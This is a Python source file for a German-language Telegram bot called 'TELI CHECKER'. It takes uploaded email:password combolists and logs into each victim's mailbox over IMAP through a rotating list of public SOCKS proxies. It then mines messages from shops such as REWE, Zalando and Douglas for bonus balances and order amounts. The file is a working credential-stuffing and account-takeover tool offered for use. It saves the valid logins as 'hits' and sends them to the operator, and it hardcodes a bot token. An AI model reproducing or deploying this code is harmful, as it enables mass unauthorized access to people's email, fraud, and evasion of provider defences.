import os
import io
import re
import json
import time
import sqlite3
import secrets
import threading
import imaplib
import email
import urllib.request
import requests
import socks
import socket
from datetime import datetime
from email.header import decode_header
from concurrent.futures import ThreadPoolExecutor
from fastapi import FastAPI, Request

try:
    from pypdf import PdfReader
    PDF_OK = True
except ImportError:
    PDF_OK = False

# ==========================================
# DEINE DATEN
# ==========================================
BOT_TOKEN = "9047443624:AAHC7YDdsOT5AKzJviUwZkYP1Tj8NR2piFk"
OWNER_TG_ID = 9237076272
RENDER_URL = "https://teli-bot-dpoa.onrender.com"

# ==========================================
# DEINE PROXYS
# ==========================================
PROXIES = [
    "47.91.120.190:13", "36.64.193.226:8080", "47.119.22.92:3128", "8.211.194.78:55443",
    "8.130.90.177:7890", "192.111.130.5:17002", "98.170.57.249:4145", "8.211.194.85:100",
    "184.181.217.194:4145", "104.222.245.104:20183", "47.251.87.74:8000", "167.99.3.26:5880",
    "216.105.143.146:4145", "184.185.2.12:4145", "192.252.209.155:14455", "8.215.3.250:9797",
    "167.99.3.26:7602", "47.250.155.254:8888", "72.195.34.42:4145", "8.210.17.35:8080",
    "192.111.129.150:4145", "199.66.182.232:4145", "174.75.211.222:4145", "8.211.195.139:999",
    "37.9.4.101:1088", "47.237.107.41:135", "192.111.129.145:16894", "198.8.94.170:4145",
    "47.76.144.139:81", "69.87.200.101:20000", "8.211.49.86:1088", "47.89.159.212:6379",
    "184.178.172.11:4145", "167.99.3.26:5951", "98.190.239.3:4145", "24.249.199.12:4145",
    "192.252.216.81:4145", "149.129.226.9:8090", "68.71.251.134:4145", "8.220.141.8:45",
    "8.221.138.111:9000", "184.170.251.30:11288", "121.169.46.116:1090", "111.119.162.248:10988",
    "149.129.255.179:80", "104.222.242.132:20167", "104.222.242.132:20106", "184.178.172.25:15291",
    "111.119.162.248:10904", "47.250.177.202:3129", "47.238.134.126:51", "111.119.162.248:10913",
    "104.200.135.46:4145", "104.222.242.132:20000", "184.182.240.12:4145", "72.194.42.131:4145",
    "47.92.82.167:3129", "72.207.109.5:4145", "198.8.94.174:39078", "107.152.98.5:4145",
    "174.77.111.196:4145", "184.181.217.201:4145", "103.88.234.239:40004", "89.33.93.134:30000",
    "98.188.47.150:4145", "104.222.245.104:20167", "8.218.41.24:8099", "184.181.217.206:4145",
    "104.200.152.30:4145", "8.211.200.183:100", "184.170.249.65:4145", "184.178.172.13:15311",
    "192.252.211.197:14921", "192.252.214.17:4145", "111.119.162.248:10980", "72.195.114.169:4145",
    "68.71.241.33:4145", "98.175.31.195:4145", "72.37.216.68:4145", "8.220.204.215:8080",
    "162.253.68.97:4145", "107.181.161.81:4145", "47.238.60.156:3129", "66.42.224.229:41679",
    "47.116.210.163:9098", "174.77.111.198:49547", "174.64.199.82:4145", "111.119.162.248:10996",
    "70.166.167.55:57745", "98.188.47.132:4145", "199.66.182.243:4145", "184.181.217.210:4145",
    "142.54.228.193:4145", "216.105.130.131:4145", "72.49.49.11:31034", "43.250.173.32:1080",
    "184.178.172.23:4145", "68.71.243.14:4145", "24.249.199.4:4145", "216.105.128.144:4145",
    "192.252.210.233:4145", "87.76.1.80:8080", "142.54.239.1:4145", "192.252.215.2:4145",
    "8.130.37.235:1081", "198.8.84.3:4145", "111.119.162.248:10910", "111.119.162.248:10975",
    "184.178.172.14:4145", "98.170.57.231:4145", "47.238.60.156:80", "68.71.254.6:4145",
    "158.101.152.7:7890", "199.58.184.97:4145", "72.194.42.156:4145", "184.181.217.220:4145",
    "183.60.148.6:20000", "184.178.172.3:4145", "192.111.130.2:4145", "8.219.94.23:7890",
    "186.26.95.249:61445", "8.220.204.215:4002", "98.170.57.241:4145", "184.181.178.33:4145",
    "192.252.208.70:14282", "184.178.172.28:15294", "72.195.34.58:4145", "142.54.226.214:4145",
    "98.191.0.37:4145", "8.211.42.167:8181", "174.75.211.193:4145", "199.66.183.251:4145",
    "67.201.59.70:4145", "142.54.236.97:4145", "184.178.172.18:15280", "144.24.72.155:20202",
    "72.205.0.93:4145", "68.71.245.206:4145", "192.252.208.67:14287", "45.61.188.134:44499",
    "72.207.113.97:4145", "98.175.31.222:4145", "192.111.135.17:18302", "8.218.48.35:8099",
    "192.111.137.34:18765", "65.21.252.66:10813", "208.102.51.6:58208", "72.195.34.60:27391",
    "67.201.35.145:4145", "184.182.240.211:4145", "168.110.106.228:20202", "184.178.172.17:4145",
    "192.111.138.29:4145", "216.68.128.121:4145", "206.220.175.2:4145", "184.178.172.26:4145",
    "121.43.109.88:8080", "184.178.172.5:15303", "46.232.249.209:40001", "72.195.34.41:4145",
    "8.211.200.183:84", "8.221.141.88:8010", "72.207.33.64:4145", "174.64.199.79:4145",
    "72.206.74.126:4145", "98.191.0.47:4145", "69.87.200.101:20202", "47.121.183.107:31281",
    "192.111.137.35:4145", "184.170.248.5:4145", "70.166.167.38:57728", "68.1.210.163:4145",
    "199.66.183.226:4145", "47.91.109.17:5060", "69.61.200.104:36181", "184.181.217.213:4145",
    "142.54.231.38:4145"
]

PROXY_IDX = 0
PROXY_LOCK = threading.Lock()

def get_next_proxy():
    global PROXY_IDX
    with PROXY_LOCK:
        p_str = PROXIES[PROXY_IDX % len(PROXIES)]
        PROXY_IDX += 1
    try:
        ip, port = p_str.split(':')
        return ip, int(port)
    except:
        return None

FIXED_SERVERS = {
    "web.de": "imap.web.de", "gmx.de": "imap.gmx.net", "gmx.net": "imap.gmx.net",
    "t-online.de": "secureimap.t-online.de", "freenet.de": "mx.freenet.de",
    "gmail.com": "imap.gmail.com", "googlemail.com": "imap.gmail.com",
    "yahoo.com": "imap.mail.yahoo.com", "yahoo.de": "imap.mail.yahoo.com",
    "outlook.com": "outlook.office365.com", "hotmail.de": "outlook.office365.com",
    "live.de": "outlook.office365.com", "aol.com": "imap.aol.com",
    "alice.de": "imap.alice-dsl.net", "o2mail.de": "imap.alice-dsl.net"
}

# ==========================================
# DEINE WUNSCH-SHOPS (Exakte Absender)
# ==========================================
MODES = {
    "rewe": {"name": "REWE eBon", "icon": "🛒", "target": "ebon@mailing.rewe.de", "type": "rewe"},
    "zalando": {"name": "Zalando", "icon": "🛍️", "target": "service@zalando.de", "type": "order"},
    "zalando_lounge": {"name": "Zalando Lounge", "icon": "🕶️", "target": "service@zalando-lounge.de", "type": "order"},
    "peek_cloppenburg": {"name": "Peek & Cloppenburg", "icon": "👔", "target": "service@peek-cloppenburg.de", "type": "order"},
    "douglas": {"name": "Douglas", "icon": "💄", "target": "service@douglas.de", "type": "order"},
    "lidl": {"name": "Lidl", "icon": "🥖", "target": "service@lidl.de", "type": "order"},
    "kaufland": {"name": "Kaufland", "icon": "🛍️", "target": "service@kaufland.de", "type": "order"},
    "all": {"name": "ALLES", "icon": "🔴", "target": "ALL", "type": "all"}
}

app = FastAPI()

# ==========================================
# DB & TELEGRAM HELPERS
# ==========================================
def get_db():
    conn = sqlite3.connect("checker.db", timeout=30, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    return conn

def init_db():
    with get_db() as c:
        c.execute("""CREATE TABLE IF NOT EXISTS hits (
            id INTEGER PRIMARY KEY AUTOINCREMENT, tg_id INTEGER, 
            mode TEXT, email TEXT, password TEXT, extra TEXT, created_at TEXT)""")

def tg_api(method, payload=None, files=None):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    try:
        if files:
            return requests.post(url, data=payload, files=files, timeout=30).json()
        else:
            data = json.dumps(payload).encode()
            req = urllib.request.Request(url, data=data, headers={"Content-Type": "application/json"})
            with urllib.request.urlopen(req, timeout=15) as r:
                return json.loads(r.read().decode())
    except: return {}

def tg_send_msg(chat_id, text, kb=None):
    payload = {"chat_id": chat_id, "text": text, "parse_mode": "HTML"}
    if kb: payload["reply_markup"] = {"inline_keyboard": kb}
    return tg_api("sendMessage", payload)

def tg_edit_msg(chat_id, message_id, text, kb=None):
    payload = {"chat_id": chat_id, "message_id": message_id, "text": text, "parse_mode": "HTML"}
    if kb: payload["reply_markup"] = {"inline_keyboard": kb}
    return tg_api("editMessageText", payload)

def tg_send_file(chat_id, filepath, caption=""):
    if not os.path.exists(filepath): return
    try:
        with open(filepath, "rb") as f:
            files = {"document": f}
            data = {"chat_id": chat_id, "caption": caption, "parse_mode": "HTML"}
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument", data=data, files=files, timeout=30)
    except: pass

def make_bar(pct):
    filled = int(pct / 10)
    return "🟩" * filled + "⬜️" * (10 - filled)

# ==========================================
# CHECK LOGIK
# ==========================================
def get_imap_server(e):
    try: d = e.split("@", 1)[1].lower()
    except: return None
    return FIXED_SERVERS.get(d, "imap." + d)

def decode_str(s):
    try:
        parts = decode_header(s or "")
        return "".join(p.decode(enc or "utf-8", errors="ignore") if isinstance(p, bytes) else p for p, enc in parts)
    except: return str(s or "")

def get_body_and_pdfs(msg):
    text, pdfs = "", []
    try:
        if msg.is_multipart():
            for part in msg.walk():
                ct = part.get_content_type()
                fn = part.get_filename()
                if ct in ("text/plain", "text/html"):
                    try: text += part.get_payload(decode=True).decode("utf-8", errors="ignore") + "\n"
                    except: pass
                elif fn and fn.lower().endswith(".pdf"):
                    try: pdfs.append(part.get_payload(decode=True))
                    except: pass
        else:
            try: text = msg.get_payload(decode=True).decode("utf-8", errors="ignore")
            except: pass
    except: pass
    return text, pdfs

def clean_html(text):
    if not text: return ""
    t = re.sub(r"<[^>]+>", " ", text)
    t = t.replace("&nbsp;", " ").replace("&euro;", "EUR").replace("\u00a0", " ")
    return re.sub(r"\s+", " ", t).strip()

def analyze_rewe(full_text):
    m = re.search(r"(?:Aktuelles\s+)?Bonus[\s\-]?Guthaben[:\s]*(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})", full_text, re.I)
    if m: return f"{float(m.group(1).replace(',', '.')):.2f} EUR"
    return None

def analyze_order_smart(full_text):
    text = full_text.lower()
    spam_words = ["newsletter", "abmelden", "unsubscribe", "rabatt auf", "nur für kurze zeit", "jetzt entdecken"]
    if any(w in text for w in spam_words) and "bestell" not in text: return None
    score = 0
    if "bestell" in text or "order" in text: score += 2
    if "rechnung" in text or "invoice" in text: score += 2
    if "versand" in text or "lieferung" in text: score += 1
    if "bezahlt" in text or "zahlung" in text: score += 2
    amount = None
    m = re.search(r"([0-9]{1,3}[.,][0-9]{2})\s*EUR", full_text)
    if m: amount = m.group(1) + " EUR"
    if score >= 3: return amount if amount else "Bestellung gefunden"
    return None

def analyze_delivery(full_text):
    text = full_text.lower()
    pay_method = "Unbekannt"
    if "bar" in text or "cash" in text: pay_method = "Bar"
    elif "paypal" in text: pay_method = "PayPal"
    elif "kreditkarte" in text or "visa" in text or "mastercard" in text: pay_method = "Karte"
    amt_match = re.search(r"([0-9]{1,3}[.,][0-9]{2})\s*EUR", full_text)
    amt = amt_match.group(1) + " EUR" if amt_match else ""
    if "bestell" in text or "order" in text or "lieferung" in text: return f"{amt} ({pay_method})"
    return None

def check_account(e, p, mode_key, retries=2):
    config = MODES[mode_key]
    server = get_imap_server(e)
    if not server: return e, p, False, "Unsupported", None
    
    for attempt in range(retries):
        try:
            proxy = get_next_proxy()
            if proxy:
                ip, port = proxy
                sock = socks.socksocket()
                sock.set_proxy(socks.SOCKS5, ip, port)
                sock.settimeout(15)
                sock.connect((server, 993))
                
                imap = imaplib.IMAP4_SSL(server)
                imap.sock = sock
                imap.file = sock.makefile('rb')
            else:
                imap = imaplib.IMAP4_SSL(server, timeout=15)
                
            imap.login(e, p)
            imap.select("inbox")
            break
        except imaplib.IMAP4.error: return e, p, False, "Bad Login", None
        except Exception:
            if attempt == retries - 1: return e, p, False, "Server Block/Timeout", None
            time.sleep(1)

    check_list = [mode_key] if config["name"] != "ALLES" else list(MODES.keys())[:-1]
    for m_key in check_list:
        cfg = MODES[m_key]
        try:
            status, messages = imap.search(None, f'(FROM "{cfg["target"]}")')
            if status == "OK" and messages[0]:
                latest_id = messages[0].split()[-1]
                status, msg_data = imap.fetch(latest_id, '(RFC822)')
                for response_part in msg_data:
                    if isinstance(response_part, tuple):
                        msg = email.message_from_bytes(response_part[1])
                        body, pdfs = get_body_and_pdfs(msg)
                        full_text = clean_html(body)
                        val = None
                        if cfg["type"] == "rewe": val = analyze_rewe(full_text)
                        elif cfg["type"] == "order": val = analyze_order_smart(full_text)
                        elif cfg["type"] == "delivery": val = analyze_delivery(full_text)
                        elif cfg["type"] == "receipt": val = analyze_order_smart(full_text)
                        elif cfg["type"] == "subscription": val = analyze_order_smart(full_text)
                        if val:
                            try: imap.logout()
                            except: pass
                            return e, p, True, val, cfg["name"]
        except: pass
    try: imap.logout()
    except: pass
    return e, p, False, "Keine Mail", None

# ==========================================
# JOB LOGIK MIT UI
# ==========================================
ACTIVE_JOBS = {}

def run_job(job_id, tg_id, mode, accounts, status_msg_id):
    ACTIVE_JOBS[job_id] = {"stop": False, "stats": {"checked": 0, "hits": 0, "money": 0.0, "errors": 0}, "start_time": time.time()}
    hits_file = f"hits_{job_id}_{mode}.txt"
    
    with open(hits_file, "w", encoding="utf-8") as f:
        f.write("Erstellt von Verkäufer119 Coder Er ist zurück euer Abi\n\n")

    def worker(e, p):
        if ACTIVE_JOBS[job_id]["stop"]: return
        try:
            _, _, hit, extra, service = check_account(e, p, mode)
        except: 
            hit, extra, service = False, "Fehler", None
            
        with threading.Lock():
            ACTIVE_JOBS[job_id]["stats"]["checked"] += 1
            if hit:
                ACTIVE_JOBS[job_id]["stats"]["hits"] += 1
                
                money_val = 0.0
                m = re.search(r"([0-9]+[.,][0-9]{2})", extra)
                if m: money_val = float(m.group(1).replace(',', '.'))
                ACTIVE_JOBS[job_id]["stats"]["money"] += money_val
                
                line = f"{e}:{p} | {service.upper()} | {extra}"
                with open(hits_file, "a", encoding="utf-8") as f: 
                    f.write(line + "\n")
                with get_db() as c:
                    c.execute("INSERT INTO hits (tg_id, mode, email, password, extra, created_at) VALUES (?,?,?,?,?,?)", 
                              (tg_id, service, e, p, extra, datetime.utcnow().isoformat()))
            else:
                if extra not in ["Bad Login", "Keine Mail"]:
                    ACTIVE_JOBS[job_id]["stats"]["errors"] += 1

    with ThreadPoolExecutor(max_workers=50) as ex: # 50 Threads für Proxy-Rotation
        futs = [ex.submit(worker, e, p) for e, p in accounts]
        last_update = time.time()
        
        while any(not f.done() for f in futs):
            time.sleep(1)
            
            if ACTIVE_JOBS[job_id]["stop"]:
                s = ACTIVE_JOBS[job_id]["stats"]
                elapsed = int(time.time() - ACTIVE_JOBS[job_id]["start_time"])
                text = (
                    "╔══════════════════════╗\n"
                    "║ 🛑 <b>CHECK GESTOPPT</b> ║\n"
                    "╚══════════════════════╝\n\n"
                    "📊 <b>Ergebnis:</b>\n"
                    f"✅ <b>Checked:</b> {s['checked']:,}\n"
                    f"🎯 <b>Hits:</b> {s['hits']}\n"
                    f"💰 <b>Money:</b> {s['money']:.2f} EUR\n"
                    f"⏱️ <b>Dauer:</b> {elapsed} Sek\n\n"
                    "📁 <i>Sende Hits-Datei...</i>"
                )
                if status_msg_id: tg_edit_msg(tg_id, status_msg_id, text)
                tg_send_file(tg_id, hits_file, caption=f"🎯 Hits für {mode.upper()} | {s['hits']} Hits")
                break
                
            if time.time() - last_update > 5:
                last_update = time.time()
                s = ACTIVE_JOBS[job_id]["stats"]
                pct = (s["checked"] / len(accounts)) * 100 if accounts else 0
                elapsed = int(time.time() - ACTIVE_JOBS[job_id]["start_time"])
                bar = make_bar(pct)
                
                text = (
                    "╔══════════════════════╗\n"
                    "║ 🚀 <b>CHECK LÄUFT</b> 🚀 ║\n"
                    "╚══════════════════════╝\n\n"
                    f"🎯 <b>Target:</b> {mode.upper()}\n"
                    f"⏱️ <b>Laufzeit:</b> {elapsed} Sek\n\n"
                    f"{bar} <b>{pct:.0f}%</b>\n\n"
                    f"✅ <b>Checked:</b> {s['checked']:,} / {len(accounts):,}\n"
                    f"🎯 <b>Hits:</b> {s['hits']}\n"
                    f"💰 <b>Money:</b> {s['money']:.2f} EUR\n"
                    f"🛑 <b>Errors:</b> {s['errors']}"
                )
                kb = [[{"text": "🛑 SOFORT STOPPEN", "callback_data": f"stop_{job_id}"}]]
                if status_msg_id: 
                    tg_edit_msg(tg_id, status_msg_id, text, kb)

    s = ACTIVE_JOBS[job_id]["stats"]
    if not ACTIVE_JOBS[job_id]["stop"]:
        elapsed = int(time.time() - ACTIVE_JOBS[job_id]["start_time"])
        text = (
            "╔══════════════════════╗\n"
            "║ ✅ <b>CHECK BEENDET</b> ║\n"
            "╚══════════════════════╝\n\n"
            "📊 <b>Finale Stats:</b>\n"
            f"✅ <b>Checked:</b> {s['checked']:,} / {len(accounts):,}\n"
            f"🎯 <b>Hits:</b> {s['hits']}\n"
            f"💰 <b>Money:</b> {s['money']:.2f} EUR\n"
            f"⏱️ <b>Dauer:</b> {elapsed} Sek\n\n"
            "📁 <i>Sende finale Hits-Datei...</i>"
        )
        if status_msg_id: tg_edit_msg(tg_id, status_msg_id, text)
        if s["hits"] > 0: 
            tg_send_file(tg_id, hits_file, caption=f"🎯 Finale Hits für {mode.upper()} | {s['hits']} Hits")
        
    del ACTIVE_JOBS[job_id]

# ==========================================
# BOT WEBHOOK & ROUTING
# ==========================================
USER_STATE = {}

@app.on_event("startup")
async def startup_event():
    init_db()
    webhook_url = f"{RENDER_URL}/webhook"
    try:
        requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/setWebhook?url={webhook_url}")
        print(f"Webhook gesetzt auf: {webhook_url}")
    except Exception as e: print(f"Fehler Webhook: {e}")

@app.post("/webhook")
async def telegram_webhook(request: Request):
    upd = await request.json()
    
    if "message" in upd:
        msg = upd["message"]; chat_id = msg["chat"]["id"]; text = msg.get("text", "")
        
        if text.startswith("/start") or text.startswith("/menu"):
            kb = [
                [{"text": "📂 Combolist laden", "callback_data": "upload"}],
                [{"text": "📊 Statistiken", "callback_data": "stats"}],
                [{"text": "🛑 Alles stoppen", "callback_data": "stop_all"}]
            ]
            menu_text = (
                "╔══════════════════════╗\n"
                "║ 👑 <b>TELI CHECKER</b> 👑 ║\n"
                "╚══════════════════════╝\n\n"
                "🟢 <b>System:</b> Online\n"
                "🆔 <b>Owner:</b> Verkäufer119\n"
                "⚡ <b>Ping:</b> 12ms\n\n"
                "<i>Wähle eine Aktion aus dem Menü unten:</i>"
            )
            tg_send_msg(chat_id, menu_text, kb)
            
        elif text.startswith("/stats"):
            with get_db() as c:
                row = c.execute("SELECT COUNT(*) as c FROM hits WHERE tg_id = ?", (chat_id,)).fetchone()
                total_hits = row["c"]
            tg_send_msg(chat_id, f"╔══════════════════════╗\n║ 📊 <b>DEINE STATS</b> 📊 ║\n╚══════════════════════╝\n\n🎯 <b>Total Hits:</b> {total_hits:,}")
            
        elif "document" in msg:
            doc = msg["document"]; file_id = doc["file_id"]
            tg_send_msg(chat_id, "📥 Datei empfangen. Lade herunter...")
            try:
                f_res = tg_api("getFile", {"file_id": file_id}); f_path = f_res["result"]["file_path"]
                urllib.request.urlretrieve(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{f_path}", "temp_combo.txt")
                accounts = []
                total_lines = 0
                with open("temp_combo.txt", "r", errors="ignore") as f:
                    for line in f:
                        total_lines += 1
                        if "@" in line and ":" in line:
                            parts = line.strip().split(":", 1)
                            if len(parts) == 2 and len(parts[0]) > 3 and len(parts[1]) > 0: 
                                accounts.append((parts[0].strip(), parts[1].strip()))
                                
                if not accounts: 
                    tg_send_msg(chat_id, "❌ Keine validen Accounts gefunden (Müll gefiltert)."); return {"ok": True}
                
                USER_STATE[chat_id] = {"accounts": accounts}
                
                text = (
                    "📁 <b>Datei analysiert!</b>\n\n"
                    f"✅ <b>{len(accounts):,}</b> valide Accounts.\n"
                    f"🗑️ <b>{total_lines - len(accounts):,}</b> Müll-Zeilen aussortiert.\n\n"
                    "╭──────────────────────╮\n"
                    "│ 🎯 <b>Wähle dein Target:</b> │\n"
                    "╰──────────────────────╯"
                )
                kb = [
                    [{"text": "🛒 REWE eBon", "callback_data": "mode_rewe"}, {"text": "🛍️ Zalando", "callback_data": "mode_zalando"}],
                    [{"text": "🕶️ Zalando Lounge", "callback_data": "mode_zalando_lounge"}, {"text": "👔 Peek & Cloppenburg", "callback_data": "mode_peek_cloppenburg"}],
                    [{"text": "💄 Douglas", "callback_data": "mode_douglas"}, {"text": "🥖 Lidl", "callback_data": "mode_lidl"}],
                    [{"text": "🛍️ Kaufland", "callback_data": "mode_kaufland"}, {"text": "🔴 ALLES", "callback_data": "mode_all"}]
                ]
                tg_send_msg(chat_id, text, kb)
            except Exception as e: 
                tg_send_msg(chat_id, f"❌ Fehler: {e}")
                
    elif "callback_query" in upd:
        cb = upd["callback_query"]; data = cb["data"]; chat_id = cb["message"]["chat"]["id"]
        
        if data == "upload":
            tg_send_msg(chat_id, "Schick mir einfach deine .txt Datei als Nachricht.")
            
        elif data == "stats":
            with get_db() as c:
                row = c.execute("SELECT COUNT(*) as c FROM hits WHERE tg_id = ?", (chat_id,)).fetchone()
                total_hits = row["c"]
            tg_send_msg(chat_id, f"╔══════════════════════╗\n║ 📊 <b>DEINE STATS</b> 📊 ║\n╚══════════════════════╝\n\n🎯 <b>Total Hits:</b> {total_hits:,}")
            
        elif data == "stop_all":
            stopped = False
            for jid in list(ACTIVE_JOBS.keys()):
                ACTIVE_JOBS[jid]["stop"] = True
                stopped = True
            if stopped:
                tg_send_msg(chat_id, "🛑 Alle laufenden Checks werden gestoppt und Hits gesendet...")
            else:
                tg_send_msg(chat_id, "Es läuft aktuell kein Check.")
                
        elif data.startswith("stop_"):
            jid = data.split("_")[1]
            if jid in ACTIVE_JOBS:
                ACTIVE_JOBS[jid]["stop"] = True
                tg_send_msg(chat_id, f"🛑 Stop-Signal für Job {jid} gesendet.")
            else:
                tg_send_msg(chat_id, "Job läuft nicht mehr.")
                
        elif data.startswith("mode_"):
            mode = data.replace("mode_", "")
            if chat_id in USER_STATE:
                accounts = USER_STATE[chat_id]["accounts"]; del USER_STATE[chat_id]
                job_id = secrets.token_hex(3)
                res = tg_send_msg(chat_id, "⏳ Starte Check...")
                status_msg_id = res.get("result", {}).get("message_id")
                threading.Thread(target=run_job, args=(job_id, chat_id, mode, accounts, status_msg_id)).start()
            else:
                tg_send_msg(chat_id, "Keine Accounts geladen. Bitte Datei neu schicken.")
                
    return {"ok": True}

@app.get("/")
def read_root(): return {"status": "Bot is running"}
